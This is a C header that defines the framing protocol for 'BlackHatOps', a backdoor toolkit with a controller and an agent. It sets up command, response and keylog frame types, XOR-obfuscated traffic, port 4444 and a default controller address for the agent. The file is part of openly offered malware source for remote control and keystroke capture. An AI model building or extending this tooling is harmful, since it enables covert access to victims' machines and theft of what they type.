/*
 * BlackHatOps wire protocol shared by server.c (controller) and
 * backdoor.c (agent).
 *
 * Every frame is:
 *   1 byte  frame type (BHO_FRAME_*)
 *   4 bytes payload length, little-endian
 *   N bytes payload
 *
 * Command payloads are XOR-encoded with BHO_CMD_XOR_KEY.
 * Response and keylog payloads are XOR-encoded with BHO_RSP_XOR_KEY.
 * There is no authentication or real encryption.
 *
 * NOTE: XOR is obfuscation, not encryption. It provides no confidentiality
 * or authentication and must not be treated as a security boundary.
 */
#ifndef BLACKHATOPS_PROTOCOL_H
#define BLACKHATOPS_PROTOCOL_H

#include <stddef.h>
#include <stdint.h>

#define BHO_CMD_XOR_KEY       0x25u
#define BHO_RSP_XOR_KEY       0x37u

#define BHO_FRAME_CMD         1u
#define BHO_FRAME_RSP         2u
#define BHO_FRAME_KEY         3u
#define BHO_FRAME_HEADER_SIZE 5u /* type + 4-byte length */

#define BHO_MAX_COMMAND       1024
#define BHO_MAX_RESPONSE      16384
#define BHO_SERVER_PORT       4444

/* Default controller address for backdoor.c. Override at build time with
 * -DBHO_DEFAULT_SERVER_IP=\"x.x.x.x\" */
#ifndef BHO_DEFAULT_SERVER_IP
#define BHO_DEFAULT_SERVER_IP "192.168.1.52"
#endif

static inline void bho_xor_bytes(unsigned char *data, size_t len, unsigned char key)
{
    for (size_t i = 0; i < len; i++) {
        data[i] ^= key;
    }
}

static inline void bho_store_u32_le(unsigned char out[4], uint32_t value)
{
    out[0] = (unsigned char)(value & 0xFFu);
    out[1] = (unsigned char)((value >> 8) & 0xFFu);
    out[2] = (unsigned char)((value >> 16) & 0xFFu);
    out[3] = (unsigned char)((value >> 24) & 0xFFu);
}

static inline uint32_t bho_load_u32_le(const unsigned char in[4])
{
    return ((uint32_t)in[0]) |
           ((uint32_t)in[1] << 8) |
           ((uint32_t)in[2] << 16) |
           ((uint32_t)in[3] << 24);
}

#endif /* BLACKHATOPS_PROTOCOL_H */
